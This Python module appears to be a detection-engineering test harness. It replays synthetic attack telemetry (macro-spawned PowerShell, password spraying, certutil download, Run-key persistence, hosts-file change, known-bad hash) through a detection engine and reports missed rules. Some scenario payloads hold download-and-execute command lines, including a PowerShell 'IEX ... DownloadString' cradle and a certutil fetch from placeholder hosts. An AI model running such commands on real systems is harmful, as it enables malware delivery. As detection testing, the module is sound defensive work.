"""Phase 51: attack simulation harness.

Each scenario is a short, synthetic telemetry sequence modeled on an
Atomic Red Team-style test, with the rule IDs it must trigger. `run_scenarios`
replays them through the real ingestion-time detection engine on a private
in-memory SQLite database, so it never touches production data. It is used by
CI (tests/test_detection_engineering.py) and the `/detection/simulate` endpoint.
"""

from __future__ import annotations

import uuid
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from typing import Any

from sqlalchemy import create_engine
from sqlalchemy.orm import Session
from sqlalchemy.pool import StaticPool


@dataclass(frozen=True)
class Scenario:
    id: str
    name: str
    techniques: tuple[str, ...]
    events: tuple[tuple[str, str, dict[str, Any]], ...]  # (event_type, source, payload)
    expect: tuple[str, ...]


SCENARIOS: tuple[Scenario, ...] = (
    Scenario(
        "SIM-001", "Macro document launches PowerShell download", ("T1204.002", "T1105"),
        (
            ("process.started", "process", {"pid": 100, "name": "winword.exe", "exe": "C:\\Program Files\\Office\\winword.exe"}),
            ("process.started", "process", {"pid": 101, "ppid": 100, "name": "powershell.exe",
                                             "cmdline": "powershell -enc SQBFAFgA", "indicators": ["office_spawns_shell", "script_engine_encoded_command"]}),
        ),
        ("TD-PROC-001", "TD-PROC-002"),
    ),
    Scenario(
        "SIM-002", "Password spraying then successful login", ("T1110", "T1078"),
        tuple([("account.login_failed", "account", {"username": "jdoe"})] * 5
              + [("account.login_success", "account", {"username": "jdoe"})]),
        ("TD-ACCT-002", "TD-SEQ-001"),
    ),
    Scenario(
        "SIM-003", "Certutil download then Run-key persistence", ("T1105", "T1547.001"),
        (
            ("process.started", "process", {"pid": 7, "name": "certutil.exe", "cmdline": "certutil -urlcache -f http://x/a.exe a.exe", "indicators": ["lolbin_download"]}),
            ("system.autorun_added", "system", {"name": "updater", "path": "C:\\Users\\a\\AppData\\a.exe", "indicators": ["suspicious_autorun_path"]}),
        ),
        ("TD-PROC-005", "TD-PERSIST-001", "TD-SEQ-002"),
    ),
    Scenario(
        "SIM-004", "Malicious PowerShell script block", ("T1059.001",),
        (("process.script_block", "process", {"script": "IEX (New-Object Net.WebClient).DownloadString('http://x')", "indicators": ["suspicious_script_block"]}),),
        ("TD-PROC-008",),
    ),
    Scenario(
        "SIM-005", "Hosts file hijack", ("T1565.001",),
        (("file.integrity_changed", "file", {"path": "/etc/hosts", "change": "modified", "indicators": ["critical_file_changed"]}),),
        ("TD-FIM-001",),
    ),
    Scenario(
        "SIM-006", "Known-bad hash executes", ("T1204",),
        (("process.started", "process", {"pid": 9, "name": "evil.exe", "sha256": "e" * 64}),),
        ("TD-IOC-001",),
    ),
)

SIM_IOC = ("sha256", "e" * 64)


def run_scenarios(extra_rules: list[dict[str, Any]] | None = None) -> list[dict[str, Any]]:
    """Replay all scenarios; returns per-scenario expected / fired / missed rule IDs."""
    import tecxe_api.models  # noqa: F401 - register tables
    from tecxe_api.db.base import Base
    from tecxe_api.models import DetectionRule, Endpoint, Event, Ioc
    from tecxe_api.services.detection_engine import process_ingested_events

    engine = create_engine("sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool)
    Base.metadata.create_all(engine)
    results: list[dict[str, Any]] = []
    try:
        with Session(engine) as db:
            db.add(Ioc(type=SIM_IOC[0], value=SIM_IOC[1], source="simulation", confidence=90))
            for rule in extra_rules or []:
                db.add(DetectionRule(id=rule["id"], name=rule.get("name", rule["id"]), status="active",
                                     source="native", definition=rule))
            db.commit()
            base = datetime.now(timezone.utc) - timedelta(minutes=5)
            for scenario in SCENARIOS:
                endpoint = Endpoint(hostname=f"sim-{scenario.id.lower()}", device_id=scenario.id)
                db.add(endpoint)
                db.flush()
                fired: set[str] = set()
                for n, (event_type, source, payload) in enumerate(scenario.events):
                    event = Event(
                        event_id=str(uuid.uuid4()), endpoint_id=endpoint.id, schema_version="1.0", source=source,
                        category=source, event_type=event_type, occurred_at=base + timedelta(seconds=n),
                        received_at=base + timedelta(seconds=n), payload=dict(payload),
                    )
                    db.add(event)
                    db.commit()
                    outcomes, _ = process_ingested_events(db, endpoint, [event])
                    fired.update(o.rule_id for o in outcomes)
                missed = sorted(set(scenario.expect) - fired)
                results.append({
                    "id": scenario.id, "name": scenario.name, "techniques": list(scenario.techniques),
                    "expected": list(scenario.expect), "fired": sorted(fired), "missed": missed, "passed": not missed,
                })
    finally:
        engine.dispose()
    return results
